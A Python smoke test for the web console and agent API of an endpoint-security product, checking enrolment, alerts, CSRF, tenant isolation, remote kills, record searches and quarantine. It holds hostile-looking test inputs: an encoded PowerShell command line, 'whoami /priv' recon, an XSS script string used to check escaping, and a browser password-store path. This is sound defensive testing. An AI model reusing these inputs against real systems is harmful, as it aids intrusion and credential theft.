"""In-process end-to-end smoke test of the console + agent API.

Exercises: signup -> registration code -> agent enroll -> alert ingest -> console,
auth (bad key -> 401), CSRF, tenant isolation, roles (owner / admin / viewer),
members and invites, the wording rules of the tenant screens, the isolation
warning, and the mail notification (dedupe, content, SMTP).
Run:  python tools/smoke_test.py   (from the server/ directory)
"""
import datetime as dt
import os
import pathlib
import re
import socketserver
import sys
import threading
import time

# use a throwaway sqlite db, or the EMPTY database SHEEPDOG_SMOKE_DB_URL names
# (MariaDB: run tools/smoke_mariadb.py, which empties a scratch database first);
# mail must start unconfigured whatever the shell has set
DB = pathlib.Path("smoke.db")
if DB.exists():
    DB.unlink()
os.environ["SHEEPDOG_DB_URL"] = os.environ.get("SHEEPDOG_SMOKE_DB_URL") or f"sqlite:///./{DB.name}"
os.environ.pop("SHEEPDOG_DB_PASSWORD", None)  # the URL above is complete
os.environ["SHEEPDOG_ENV"] = "dev"
for var in [v for v in os.environ if v.startswith("SHEEPDOG_SMTP_")] + ["SHEEPDOG_PUBLIC_URL", "SHEEPDOG_SUPPORT_EMAIL"]:
    os.environ.pop(var, None)

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
from starlette.testclient import TestClient as _TestClient  # noqa: E402
from app import i18n  # noqa: E402


class TestClient(_TestClient):
    """A browser set to Japanese: the pages follow the browser's language (app/i18n.py), and
    what this test looks for is the Japanese. English and Korean have their own part below."""

    def __init__(self, *args, lang="ja", **kwargs):
        super().__init__(*args, **kwargs)
        self.headers["accept-language"] = lang


i18n.set_lang("ja")     # what this file asks of the code directly (no request) is asked in Japanese
from app.main import app  # noqa: E402
from app.db import Base, SessionLocal, engine  # noqa: E402
from app.config import settings  # noqa: E402
from app.models import Agent, Alert, Command, Invite, Notification, Tenant, User, utcnow  # noqa: E402
from app import billing, mailer, ratelimit, sitefiles  # noqa: E402
from app.routes.console import ISOLATION_NOTE as _ISOLATION_NOTE  # noqa: E402
ISOLATION_NOTE = i18n.tr(_ISOLATION_NOTE)      # the code holds the English; this is what a Japanese page shows

# lifespan (which runs create_all) only fires under `with TestClient(...)`;
# create tables explicitly for this bare-client test.
Base.metadata.create_all(engine)


def csrf(client, path):
    html = client.get(path).text
    return re.search(r'name="csrf" value="([^"]+)"', html).group(1)


def signup(client, org, email, pw):
    t = csrf(client, "/signup")
    r = client.post("/signup", data={"org": org, "email": email, "password": pw, "csrf": t},
                    follow_redirects=False)
    assert r.status_code == 303, f"signup {org}: {r.status_code} {r.text[:200]}"


def make_token(client):
    t = csrf(client, "/pcs")
    r = client.post("/pcs/enroll-code", data={"csrf": t}, follow_redirects=True)
    m = re.search(r'class="code big">([^<]+)<', r.text)
    return m.group(1) if m else None


def add_page(client):
    """「パソコンを追加する」 as a whole: its two parts, one after the other (what was just made
    - a link, a code - is shown by whichever part is opened first)."""
    return client.get("/pcs/add").text + client.get("/pcs/add?how=code").text


def post(client, path, page, **data):
    """POST a console form with the CSRF token of `page`."""
    return client.post(path, data={**data, "csrf": csrf(client, page)}, follow_redirects=False)


SETTINGS_PARTS = ("notify", "staff", "update", "net", "people", "me", "about")
def settings_all(client):
    """Everything the settings say: they show one part at a time (?s=)."""
    return "".join(client.get(f"/settings?s={k}").text for k in SETTINGS_PARTS)


def pc_text(client, pc=None):
    """Everything the pages of one PC say: its parts have a page each (Home, Running apps,
    PC security, Details, Settings), and what was just done is said on the first one that is opened."""
    pc = pc or PC
    return "".join(client.get(pc + part).text for part in ("", "/apps", "/guard", "/about", "/settings"))


def pc_line(client, pc=None):
    """The PC's line in the list on the left of the first page (and of every page of a PC)."""
    m = re.search(r'<a class="pc[^"]*" href="%s"[^>]*>.*?</a>' % re.escape(pc or PC), client.get("/").text, re.S)
    return m.group(0) if m else ""


def alist(html):
    """The list on the left of Notices (the right side shows one of them)."""
    return html[html.index('<aside class="list alside'):html.index("</aside>")]


def visible(html):
    """What a person sees without opening a 「くわしい情報」 fold."""
    return re.sub(r"<details>.*?</details>", "", html, flags=re.S)


def db_set(model, where, **values):
    with SessionLocal() as s:
        n = s.query(model).filter(*where).update(values, synchronize_session=False)
        s.commit()
        return n


ok = 0


failed = []


def check(cond, label):
    global ok
    if not cond and os.environ.get("SHEEPDOG_SMOKE_ALL"):      # to see everything a change broke, in one run
        failed.append(label)
        print(f"  FAIL: {label}")
        return
    assert cond, f"FAIL: {label}"
    print(f"  ok: {label}")
    ok += 1


_tick = iter(range(1, 1000))


def alert(rule_id, title, level, category="process_creation", **fields):
    # like the agent, every event has its own millisecond: the server takes the same
    # time + rule + event from the same PC for a resend and stores it once
    return {"time": f"2026-07-06T06:00:00.{next(_tick):03d}Z", "host": "WIN-A", "rule_id": rule_id, "title": title,
            "level": level, "category": category, "event_id": 1, "fields": fields}


# --- unauthenticated console redirects to login ---
anon = TestClient(app)
r = anon.get("/alerts", follow_redirects=False)
check(r.status_code == 303 and r.headers["location"] == "/login", "unauth /alerts -> 303 /login")

# --- tenant A: signup, enroll agent, ingest ---
A = TestClient(app)
signup(A, "AcmeA", "a@acme.test", "password-A1")
check("まだパソコンが登録されていません" in A.get("/").text, "home says so when no PC is registered yet")
token = make_token(A)
check(token is not None and re.fullmatch(r"[A-Z2-9]{4}-[A-Z2-9]{4}-[A-Z2-9]{4}", token) is not None,
      "enroll code issued as XXXX-XXXX-XXXX")
check(token not in add_page(A), "the enroll code is shown only once")

agent = TestClient(app)
# the code is typed by hand: lower case, spaces and missing dashes must still match
typed = " " + token.replace("-", " ").lower() + " "
r = agent.post("/api/v1/enroll", json={"token": typed, "hostname": "WIN-A",
                                       "os": "Windows 11", "version": "0.1.0", "user": "鈴木"})
check(r.status_code == 200, "agent enroll with a hand-typed code -> 200")
key = r.json()["agent_key"]
AUTH = {"Authorization": f"Bearer {key}"}
pcs_html = A.get("/pcs").text
m = re.search(r'href="/pcs/(\d+)"', pcs_html)
check(m is not None and "鈴木" in pcs_html and "WIN-A" in pcs_html, "the PC is listed by its user's name")
agent_ui_id = int(m.group(1))
PC = f"/pcs/{agent_ui_id}"
check('value="鈴木"' in pc_text(A), "enrolled user name shown as the PC's user")
home = A.get("/").text
check("問題は見つかっていません" in home and "1 / 1 台" in home, "home states in one sentence that nothing is wrong")

r = agent.post("/api/v1/alerts", headers=AUTH, json={"alerts": [
    alert("ps_encoded_hidden", "PowerShell EncodedCommand", "high",
          Image="C:\\pwsh.exe", CommandLine="powershell -enc AAAA", ProcessId="4242"),
    alert("proc_whoami", "whoami recon", "low", Image="C:\\whoami.exe", CommandLine="whoami /priv"),
]})
check(r.status_code == 200 and r.json()["stored"] == 2, "ingest 2 alerts")
with SessionLocal() as s:
    first_alert_id = s.query(Alert).filter(Alert.rule_id == "ps_encoded_hidden").one().id
    n0 = s.query(Notification).one()
check(n0.state == "logged" and n0.alert_id == first_alert_id,
      "mail not configured: nothing is sent, the notification is only logged")

# --- the words come from rule_texts.json (generated from the rules; never edited here) ---
from app.plain import RULE_TEXTS, explain  # noqa: E402
parts = [explain(rid, "process_creation", "high") for rid in RULE_TEXTS]
check(len(RULE_TEXTS) >= 50 and all(p["title"] and p["what"].endswith("。") and p["why"] and "ください" in p["todo"]
                                     for p in parts),
      "every rule in rule_texts.json yields the four parts (what / why / what to do)")
e = explain("shadow_delete_vssadmin", "process_creation", "critical")
check(e["why"] == "ファイルを暗号化する攻撃の直前に行われる操作です。"
      and e["todo"] == "すぐにパソコンをネットワークから切り離してください。", "the `do` text is split into background and request")

# --- auth: bad key rejected ---
r = agent.post("/api/v1/alerts", headers={"Authorization": "Bearer nope"}, json={"alerts": []})
check(r.status_code == 401, "bad agent key -> 401")

# --- bad enroll token rejected ---
r = agent.post("/api/v1/enroll", json={"token": "bogustoken12345", "hostname": "x"})
check(r.status_code == 401, "bad enroll token -> 401")

# --- a column added to a model also reaches the databases that already exist ---
# create_all() makes a column only together with its table. tools/schema_base.json is what the
# databases in use have had since 2026-12-29: a column a model has on top of that must be in
# db._ADDED_COLUMNS (ensure_columns adds it at start), or every query of that table fails there
# while a fresh database - this test's - works. A new table goes into the file as it is first made.
from app import db as _db
from app.models import Base as _Base
_base = __import__("json").loads((pathlib.Path(__file__).parent / "schema_base.json").read_text(encoding="utf-8"))
_later = {t: {n for n, _ in cols} for t, cols in _db._ADDED_COLUMNS.items()}
missed = sorted(f"{t.name}.{c.name}" for t in _Base.metadata.sorted_tables for c in t.columns
                if t.name not in _base or (c.name not in _base[t.name] and c.name not in _later.get(t.name, ())))
check(not missed, "every column the models have is one an existing database has or is given at start "
      f"(add to db._ADDED_COLUMNS, or a new table to tools/schema_base.json): {missed}")

# --- console: A sees its alerts, in plain words ---
lst = A.get("/alerts").text
html = A.get(f"/alerts/{first_alert_id}").text
check("中身を隠した命令が、見えない窓で実行されました" in alist(lst) and f'href="/alerts/{first_alert_id}"' in alist(lst)
      and "PowerShell EncodedCommand" in html and "whoami recon" not in visible(A.get("/alerts?show=ref").text)
      and 'href="/alerts/' in alist(A.get("/alerts?show=ref").text), "A sees its alerts: a line each on the left, each leading to its own page")
check("何が起きたか" not in alist(lst) and "PowerShell EncodedCommand" not in alist(lst) and 'action="/alerts/' not in alist(lst)
      and '<div class="adetail autopick">' in lst and "何が起きたか" in lst and 'alside has-sel' not in lst
      and '<div class="adetail">' in html and 'alside has-sel' in html and "一覧に戻る" in html
      and f'<a class="pc al on" href="/alerts/{first_alert_id}" aria-current="true">' in html
      and "中身を隠した命令が、見えない窓で実行されました" in html.split("</aside>")[1],
      "お知らせ has its list on the left and one of them on the right: the first of the list until one is opened "
      "(on a narrow screen the list alone, then the one that was opened in its place)")
vis = visible(html)
check("PowerShell EncodedCommand" not in vis and "powershell -enc" not in vis
      and "ps_encoded_hidden" not in vis and "powershell -enc AAAA" in html,
      "rule name and command line appear only inside the 「くわしい情報」 fold")
for h in ("何が起きたか", "なぜ注意が必要か", "sheepdog がしたこと", "おすすめの対応"):
    assert h in vis, h
check(True, "an お知らせ is explained in the four parts")
html = A.get("/").text
check("対応が必要なことが 1 件あります" in html and "鈴木さんのパソコン" in html, "home states what needs attention")
# 「隔離」 alone is not here: it is the word for putting a file away (the one other products use, and the PC's own
# page). A PC cut off from the network is 「切り離す」, never 「隔離」.
JARGON = ("アラート", "エージェント", "ネットワークから隔離", "パソコンを隔離", "Isolate", "Kill", "Dashboard", "テナント", "トークン")
pages = {p: visible(A.get(p).text) for p in ("/", "/alerts", f"/alerts/{first_alert_id}", "/alerts?show=done",
                                             "/alerts?show=ref", "/pcs", "/pcs/add", "/pcs/add?how=code", PC, PC + "/isolate", "/settings")}
bad = [(p, w) for p, t in pages.items() for w in JARGON if w in t]
check(not bad, f"no jargon on the tenant screens outside the folds {bad}")
check(all("<script>" not in t and "onclick=" not in t for t in pages.values())
      and "script-src" not in A.get("/").headers["content-security-policy"]
      and "default-src 'self'" in A.get("/").headers["content-security-policy"],
      "pages carry no inline script (the CSP allows scripts from this server only)")
check(A.get("/static/app.css").status_code == 200 and "#009B9A" in A.get("/static/app.css").text
      and "prefers-color-scheme:dark" in A.get("/static/app.css").text
      and A.get("/static/app.js").status_code == 200, "stylesheet has the brand colour and a dark scheme")
check(A.get("/agents", follow_redirects=False).headers["location"] == "/pcs", "the old /agents address leads to /pcs")

# --- the installer offered on 「パソコンを追加する」 ---
import hashlib  # noqa: E402
import shutil  # noqa: E402
import tempfile  # noqa: E402
check(settings.installer_dir == "" and "ぱっぷすから受け取ったインストーラ" in add_page(A)
      and "/download/installer" not in add_page(A), "with no installer folder the page says the operator hands it over")
r = A.get("/download/installer", follow_redirects=False)
check(r.status_code == 303 and r.headers["location"] == "/pcs/add?how=code" and "まだ用意されていません" in add_page(A),
      "asking for an installer that is not there leads back with a plain message")
inst_dir = pathlib.Path(tempfile.mkdtemp(prefix="sd-installer-"))
settings.installer_dir = str(inst_dir)
try:
    (inst_dir / "sheepdog-9.9.9-unsigned.zip").write_bytes(b"PK unsigned build")
    (inst_dir / "sheepdog-9.9.9.zip.tmp").write_bytes(b"PK half copied")
    (inst_dir / "other.zip").write_bytes(b"PK something else")
    (inst_dir / "sheepdog-3.0.0.zip").mkdir()
    check("/download/installer" not in add_page(A)
          and A.get("/download/installer", follow_redirects=False).status_code == 303,
          "an unsigned build, a half-copied file or a folder left there is never offered")
    for ver, body in (("1.2.0", b"PK old"), ("1.10.0", b"PK newest " * 300), ("1.9.5", b"PK middle")):
        (inst_dir / f"sheepdog-{ver}.zip").write_bytes(body)
    html = add_page(A)
    digest = hashlib.sha256(b"PK newest " * 300).hexdigest()
    check('href="/download/installer"' in html and "sheepdog-1.10.0.zip (3 KB)" in html
          and "ぱっぷすから受け取ったインストーラ" not in html, "the highest version is offered, by name and size")
    check(digest in html and digest not in visible(html) and "SHA-256" not in visible(html)
          and "PAPS, N.P.O." in visible(html), "its hash sits in a fold; the publisher's name is what people are told to look at")
    check(not [w for w in JARGON if w in visible(html)], "no jargon in the installer step")
    r = A.get("/download/installer")
    check(r.status_code == 200 and r.content == b"PK newest " * 300
          and 'filename="sheepdog-1.10.0.zip"' in r.headers["content-disposition"]
          and r.headers["content-type"] == "application/zip" and "no-store" in r.headers["cache-control"]
          and r.headers.get("x-content-type-options") == "nosniff",
          "a signed-in member receives the file, as a download that is not cached")
    r = TestClient(app).get("/download/installer", follow_redirects=False)
    check(r.status_code == 303 and r.headers["location"] == "/login", "the installer is not handed to someone who is not signed in")
    (inst_dir / "sheepdog-2.0.0.zip").write_bytes(b"")
    check("sheepdog-1.10.0.zip" in add_page(A), "an empty file with a newer name is passed over")

    # the one-file form: sheepdog-setup-<version>.exe
    exe = b"MZ one signed file " * 4000
    (inst_dir / "sheepdog-setup-1.10.0.exe").write_bytes(exe)
    (inst_dir / "sheepdog-setup-7.0.0-unsigned.exe").write_bytes(b"MZ before signing")
    (inst_dir / "sheepdog-setup-7.0.0-ABCDEFGHJKMNPQRSTUVWXYZ234.exe").write_bytes(b"MZ somebody's copy, code in the name")
    (inst_dir / "sheepdog-setup-6.0.0.exe").write_bytes(b"<html>saved the wrong thing</html>")
    (inst_dir / "sheepdog-6.1.0.zip").write_bytes(b"MZ an exe renamed to zip")
    html = add_page(A)
    check("sheepdog-setup-1.10.0.exe (74 KB)" in html and "sheepdog-1.10.0.zip" not in html
          and hashlib.sha256(exe).hexdigest() in html, "of one version, the single exe is offered rather than the zip")
    check("すべて展開" not in html and "受け取ったファイルを開きます" in visible(html) and not [w for w in JARGON if w in visible(html)],
          "with the exe the steps say 'open the file': nothing to unpack")
    check("-unsigned" not in html and "ABCDEFGHJKMNPQRSTUVWXYZ234" not in html and "6.0.0" not in html and "6.1.0" not in html,
          "an unsigned exe, a copy that carries a code in its name, and files that are not what their name says are never offered")
    r = A.get("/download/installer")
    check(r.status_code == 200 and r.content == exe and 'filename="sheepdog-setup-1.10.0.exe"' in r.headers["content-disposition"]
          and r.headers["content-type"] == "application/octet-stream" and "no-store" in r.headers["cache-control"],
          "a signed-in member receives the exe under its plain name")
    (inst_dir / "sheepdog-1.11.0.zip").write_bytes(b"PK a newer release, zip only")
    check("sheepdog-1.11.0.zip" in add_page(A) and "すべて展開" in add_page(A), "a newer version wins, whatever its form")
finally:
    settings.installer_dir = ""
    shutil.rmtree(inst_dir, ignore_errors=True)

# --- tenant isolation: B cannot see A's alerts ---
B = TestClient(app)
signup(B, "AcmeB", "b@acme.test", "password-B1")
html = B.get("/alerts").text + B.get("/alerts?show=ref").text + B.get("/alerts?show=done").text + B.get("/").text
check("PowerShell EncodedCommand" not in html and "whoami recon" not in html and "鈴木" not in html
      and "中身を隠した命令" not in html, "tenant isolation: B cannot see A's alerts")
r = B.get(f"/alerts/{first_alert_id}", follow_redirects=False)
check(r.status_code == 303 and "鈴木" not in B.get("/alerts").text,
      "tenant isolation: B cannot open A's alert by its number")
r = post(B, f"/alerts/{first_alert_id}/resolve", "/alerts", resolution="benign")
with SessionLocal() as s:
    check(s.get(Alert, first_alert_id).status == "open", "tenant isolation: B cannot resolve A's alert")
check(B.get(PC, follow_redirects=False).status_code == 303
      and B.get(PC + "/isolate", follow_redirects=False).status_code == 303,
      "tenant isolation: B cannot open A's PC")

# --- CSRF: login without token rejected (stays on login) ---
X = TestClient(app)
X.get("/login")  # establish session
r = X.post("/login", data={"email": "a@acme.test", "password": "password-A1", "csrf": "wrong"},
           follow_redirects=False)
check(r.status_code == 303 and r.headers["location"] == "/login", "login with bad CSRF -> back to /login")
r = A.post(f"{PC}/isolate", data={"state": "on", "csrf": "wrong"}, follow_redirects=False)
r2 = agent.get("/api/v1/commands/pending", headers=AUTH)
check(r.status_code == 303 and r2.json() == [], "a console POST with a bad CSRF token does nothing")

# --- a link from a mail survives the login ---
L = TestClient(app)
L.get(f"/alerts/{first_alert_id}", follow_redirects=False)
r = L.post("/login", data={"email": "a@acme.test", "password": "password-A1", "csrf": csrf(L, "/login")},
           follow_redirects=False)
check(r.headers["location"] == f"/alerts/{first_alert_id}", "after login the person lands on the page the link pointed to")

# --- remote-kill command flow ---
# 1) console queues a stop command against A's agent
check(f'action="{PC}/kill"' in pc_text(A) and f'action="{PC}/kill"' in A.get(f"/alerts/{first_alert_id}").text,
      "the PC page and the alert's fold offer to stop a program")
r = post(A, f"{PC}/kill", PC, pid="1234")
check(r.status_code == 303 and r.headers["location"] == PC + "/settings", "queue-kill returns 303, to the PC's Settings (where the list of steps is)")

# 2) agent pulls pending; server should return exactly one command and flip to running
r = agent.get("/api/v1/commands/pending", headers=AUTH)
check(r.status_code == 200, "GET /api/v1/commands/pending -> 200")
cmds = r.json()
check(len(cmds) == 1 and cmds[0]["kind"] == "kill" and cmds[0]["args"] == "1234"
      and set(cmds[0]) == {"id", "kind", "args"}, "agent receives its queued kill command")
cmd_id = cmds[0]["id"]

# 3) second pull returns empty (state flipped to running)
r = agent.get("/api/v1/commands/pending", headers=AUTH)
check(r.status_code == 200 and r.json() == [], "second pull returns empty (no double-dispatch)")

# 4) agent reports the result
r = agent.patch(f"/api/v1/commands/{cmd_id}", headers=AUTH,
                json={"state": "done", "result": "killed via kernel"})
check(r.status_code == 200, "PATCH command result -> 200")
def shown(html):
    """The text of a page with its folds open: tags (and their tooltips) taken away, and what a
    script is handed (the words of app.js, which nobody sees as they are)."""
    return re.sub(r"<[^>]+>", "", re.sub(r"<script\b[^>]*>.*?</script>", "", html, flags=re.S))

page = shown(pc_text(A))
check("実行しました" in page and "killed via kernel" not in page,
      "a command that was carried out shows no technical text from the PC")

# 4b) a kill the PC could not do: the page says why, in words for the organization
def failed_kill(pid, result):
    post(A, f"{PC}/kill", PC, pid=pid)
    got = agent.get("/api/v1/commands/pending", headers=AUTH).json()
    agent.patch(f"/api/v1/commands/{got[0]['id']}", headers=AUTH, json={"state": "failed", "result": result})
    return pc_text(A)

raw = failed_kill("4321", "refused: protected by Windows (err=5)")
check("Windows が守っているアプリ" in shown(raw) and "err=5" not in shown(raw)
      and 'title="refused: protected by Windows (err=5)"' in raw,
      "a refused kill is explained in plain words; the PC's own text is only a tooltip")
check("Windows が守っているアプリ" in shown(failed_kill("4322", "IOCTL failed err=5")),
      "the same refusal from an agent with the older wording is explained too")
check("もう動いていませんでした" in shown(failed_kill("4323", "no such process (err=87)")),
      "a kill of a program that had ended says so")
check("見守りの方式が「標準」のときだけ" in shown(failed_kill("4324", "no kernel sensor (err=2)")),
      "a kill on a PC without the kernel sensor says so")
check("パソコンからの答え: kill failed (err=31)" in shown(failed_kill("4325", "kill failed (err=31)")),
      "an unknown failure shows what the PC answered")
r = post(A, f"{PC}/kill", PC, pid="4")
check(agent.get("/api/v1/commands/pending", headers=AUTH).json() == [], "a program number below 8 is refused")

# 5) tenant isolation on commands: B cannot queue a kill against A's agent
rB = post(B, f"{PC}/kill", "/pcs", pid="9999")
check(rB.status_code == 303, "B is redirected (cannot see A's agent)")
rB = post(B, f"{PC}/isolate", "/pcs", state="on")
r = agent.get("/api/v1/commands/pending", headers=AUTH)
check(r.status_code == 200 and r.json() == [],
      "tenant isolation: B's queued kill / isolate did not reach A's agent")

# --- Search records: a look into the record a PC keeps of the last days (the agent's journal.c) ---
import json as _json  # noqa: E402
from app import journal as jn  # noqa: E402
from app.models import Lookup  # noqa: E402

html = A.get("/search").text
check('href="/search"' in A.get("/").text and 'action="/search"' in html and "まだありません" in html
      and not [w for w in JARGON if w in visible(html)], "the console has a page to search the PCs' records, in plain words")
r = post(A, "/search", "/search", q="ab")
check(r.headers["location"] == "/search" and "3 文字以上" in A.get("/search").text, "two letters are not enough to search for")
r = post(A, "/search", "/search", q="x" * 101)
check(r.headers["location"] == "/search" and "100 文字まで" in A.get("/search").text, "nor are more than a hundred")
r = A.post("/search", data={"q": "Setup_Free.exe", "csrf": "wrong"}, follow_redirects=False)
with SessionLocal() as s:
    check(s.query(Lookup).count() == 0 and s.query(Command).filter(Command.kind == "journal").count() == 0,
          "nothing was asked of any PC by those three")

r = post(A, "/search", "/search", q="Setup_Free.exe", days="3")
LOOK = r.headers["location"]
check(r.status_code == 303 and re.fullmatch(r"/search/[0-9a-f]{16}", LOOK) is not None, "a search gets a page of its own")
page = A.get(LOOK).text
check("指示がまだ届いていません" in page and 'http-equiv="refresh"' in page and "Setup_Free.exe" in page,
      "the page says the question is on its way, and reloads by itself")
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
jargs = cmds[0]["args"].split(" ", 2) if cmds else []
check(len(cmds) == 1 and cmds[0]["kind"] == "journal" and len(jargs) == 3 and jargs[2] == "Setup_Free.exe"
      and 3 * 86400 <= int(jargs[1]) - int(jargs[0]) <= 3 * 86400 + 1200,
      "the PC is asked for the last three days and the words")
jid = cmds[0]["id"]
check("パソコンがさがしています" in A.get(LOOK).text, "...and the page says when the PC has the question")
sha = "ab" * 32
found = [
    {"u": 1798300000, "t": "2026-12-26T18:26:40.000Z", "c": "process_creation", "m": 0, "h": sha,
     "f": {"Image": "C:\\Users\\a\\Downloads\\Setup_Free.exe", "CommandLine": "Setup_Free.exe /S <script>alert(1)</script>",
           "ParentImage": "C:\\Windows\\explorer.exe"}},
    "not a line", {"u": "soon"}, {"c": "process_creation"},
    {"u": 1798300009, "c": "file_event", "m": 0, "h": "ZZ",
     "f": {"TargetFilename": "C:\\x\\a.ps1", "Image": "C:\\Users\\a\\Downloads\\Setup_Free.exe", "Bad": {"nested": 1}, "Ctl": "a\x00b\x1b[31m"}},
    {"u": 1798300005, "c": "registry_event", "m": 1, "h": "",
     "f": {"Image": "C:\\Users\\a\\Downloads\\Setup_Free.exe", "Details": "updater",
           "TargetObject": "HKU\\S-1-5-21\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"}},
]
answer = {"oldest": 1798000000, "scanned": 1234, "matched": 7, "events": found}
check(agent.post(f"/api/v1/commands/{jid}/data", headers={"Authorization": "Bearer nope"}, json=answer).status_code == 401
      and agent.post(f"/api/v1/commands/{cmd_id}/data", headers=AUTH, json=answer).status_code == 404
      and agent.post("/api/v1/commands/999999/data", headers=AUTH, json=answer).status_code == 404,
      "an answer is taken only from the PC that was asked, and only for a question about its record")
r = agent.post(f"/api/v1/commands/{jid}/data", headers=AUTH, json=answer)
check(r.status_code == 200 and r.json()["stored"] == 3, "the PC's answer is stored: the three lines that are lines")
check(agent.post(f"/api/v1/commands/{jid}/data", headers=AUTH, json=answer).status_code == 409, "...once")
agent.patch(f"/api/v1/commands/{jid}", headers=AUTH,
            json={"state": "done", "result": "journal: sent 3 of 7 (looked at 1234, from 1798000000)"})
with SessionLocal() as s:
    kept = _json.loads(s.query(Lookup).filter(Lookup.command_id == jid).one().events)
check([e["u"] for e in kept] == [1798300000, 1798300005, 1798300009] and kept[2]["h"] == ""
      and kept[2]["f"] == {"TargetFilename": "C:\\x\\a.ps1", "Image": "C:\\Users\\a\\Downloads\\Setup_Free.exe", "Ctl": "ab[31m"},
      "the lines are put in the order of time; what is not text, and control characters, are left out")
page = A.get(LOOK).text
check("アプリの起動" in page and "<b>Setup_Free.exe</b>" in page and "explorer.exe が起動" in page
      and "Windows の設定の変更" in page and "CurrentVersion\\Run" in page and "不審な動き" in page and sha in page,
      "the answer is shown line by line: what started, who started it, its fingerprint, what a rule matched")
check("<script>alert(1)</script>" not in page and "&lt;script&gt;alert(1)&lt;/script&gt;" in page, "what a PC sent is shown as text, never as part of the page")
check("1234 行を調べました" in page and "あと 4 行" in page and 'http-equiv="refresh"' not in page and "3 行が届きました" in page,
      "the page says how much the PC looked at and that more matched than came; it no longer reloads")
check(f'href="/search?q={sha}"' in page and f'value="{sha}"' in A.get(f"/search?q={sha}").text,
      "a fingerprint can be looked for on all PCs with one click")
html = A.get("/search").text
check("「Setup_Free.exe」をさがす" in html and "1 / 1 台" in html and "7 行" in html, "the search is on the list of searches")
check(B.get(LOOK, follow_redirects=False).headers["location"] == "/search" and "Setup_Free" not in B.get("/search").text,
      "tenant isolation: B sees neither the search nor its answer")
page = shown(pc_text(A))
check("パソコンの記録をさがす" in page and "Setup_Free" not in page and "journal: sent" not in page,
      "the PC's page lists the question among the commands, without the words")

# what happened around a notice
html = A.get(f"/alerts/{first_alert_id}").text
check(f'action="/alerts/{first_alert_id}/around"' in html and "前後の記録を取り寄せる" in html and "取り寄せた記録を見る" not in html,
      "an お知らせ offers to fetch what happened around it")
r = post(A, f"/alerts/{first_alert_id}/around", f"/alerts/{first_alert_id}")
AROUND = r.headers["location"]
cmds = agent.get("/api/v1/commands/pending", headers=AUTH).json()
aargs = cmds[0]["args"].split(" ") if cmds else []
at0 = int(dt.datetime(2026, 7, 6, 6, 0, 0, tzinfo=dt.timezone.utc).timestamp())
check(re.fullmatch(r"/search/[0-9a-f]{16}", AROUND) is not None and len(cmds) == 1 and cmds[0]["kind"] == "journal"
      and aargs == [str(at0 - 600), str(at0 + 300)],
      "the PC is asked for ten minutes before the event to five minutes after it, by the event's own time, with no words")
html = A.get(f"/alerts/{first_alert_id}").text
check(f'href="{AROUND}"' in html and "もう一度取り寄せる" in html, "the お知らせ links to what was fetched")
check("の前後" in A.get(AROUND).text and f'href="/alerts/{first_alert_id}"' in A.get(AROUND).text, "...and the answer's page leads back to it")
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "failed", "result": "unknown kind"})
page = A.get(AROUND).text
check("古い版" in page and "unknown kind" not in shown(page) and 'http-equiv="refresh"' not in page,
      "a PC whose sheepdog is too old to keep a record: the page says so in plain words")
check(post(B, f"/alerts/{first_alert_id}/around", "/alerts").headers["location"] == "/alerts"
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [],
      "tenant isolation: B cannot make A's PC send anything")

# an answer larger than the column is cut from the old end, and stays JSON
many = jn.clean([{"u": 1798300000 + i, "c": "process_creation", "m": 0, "h": "", "f": {"CommandLine": "x" * 2000, "n": str(i)}}
                 for i in range(700)])
text_, dropped = jn.dumps(many)
back = _json.loads(text_)
check(len(many) == jn.MAX_EVENTS and many[-1]["f"]["n"] == "699" and dropped > 0 and len(text_) <= jn.MAX_STORED
      and back[-1]["f"]["n"] == "699" and len(back) == len(many) - dropped,
      "of more lines than are kept, and of more text than fits, the newest stay")

# what PCs sent is kept for a limited time
check(settings.retain_lookup_days == 30, "answers are kept 30 days unless the server is told otherwise")
db_set(Lookup, [Lookup.batch == LOOK.rsplit("/", 1)[1]], created_at=utcnow() - dt.timedelta(days=31))
A.get("/search")
with SessionLocal() as s:
    left = [x.batch for x in s.query(Lookup).all()]
check(left == [AROUND.rsplit("/", 1)[1]] and A.get(LOOK, follow_redirects=False).headers["location"] == "/search"
      and "Setup_Free" not in A.get("/search").text,
      "after that time an answer is gone")

# --- Quarantined files: a program file put away on a PC, put back, deleted (the agent's vault.c) ---
from app import vault as vt  # noqa: E402
from app.models import Stored  # noqa: E402

def vpost(client, url, page, place):
    """POST a console form that names a file's place (the field is called path, like post()'s own argument)."""
    return client.post(url, data={"path": place, "csrf": csrf(client, page)}, follow_redirects=False)


EVIL = "C:\\Users\\suzuki\\Downloads\\{1F2E}\\setup_free.exe"
check(vt.clean_path(EVIL) == (EVIL, "") and vt.clean_path("\\Device\\HarddiskVolume3\\Users\\a\\x.exe")[1] == ""
      and vt.clean_path("setup_free.exe")[1] != "" and vt.clean_path("\\\\server\\share\\x.exe")[1] != ""
      and vt.clean_path("C:\\" + "x" * 240)[1] != "",
      "a place to put away is a whole place on a disk, not longer than the command can carry")
check(vt.offer(EVIL) and vt.offer("C:\\Users\\a\\tool") and not vt.offer("C:\\Windows\\System32\\cmd.exe")
      and not vt.offer("C:\\Users\\a\\letter.docx") and not vt.offer("C:\\Program Files\\sheepdog\\sheepdog.exe")
      and vt.places({"Image": "C:\\Windows\\System32\\cmd.exe", "TargetFilename": EVIL, "CommandLine": "C:\\x\\y.exe", "ImageLoaded": EVIL}) == [EVIL],
      "a page offers the button for programs somebody brought, not for Windows, documents or sheepdog")
STORE = "C:\\Users\\suzuki\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data"
check(vt.places({"Image": EVIL, "TargetFilename": STORE, "Reach": "many", "Reader": "unsigned", "Browsers": "chrome,edge", "Kinds": "passwords"}) == [EVIL]
      and vt.places({"Image": "C:\\Windows\\System32\\cmd.exe", "TargetFilename": STORE, "Reach": "one", "Reader": "tool", "Browsers": "chrome", "Kinds": "passwords"}) == [],
      "when a program read the browser's saved passwords, the program can be put away - never the browser's own file")
check(vt.put_result("vault: put 0123456789abcdef " + "cd" * 32 + " 4096 stopped=2") == ("0123456789abcdef", "cd" * 32, 4096, 2)
      and vt.put_result("vault: put ../x " + "cd" * 32 + " 1 stopped=0") is None and vt.put_result("vault: in use") is None,
      "the PC's answer to a put is read strictly")

html = pc_text(A)
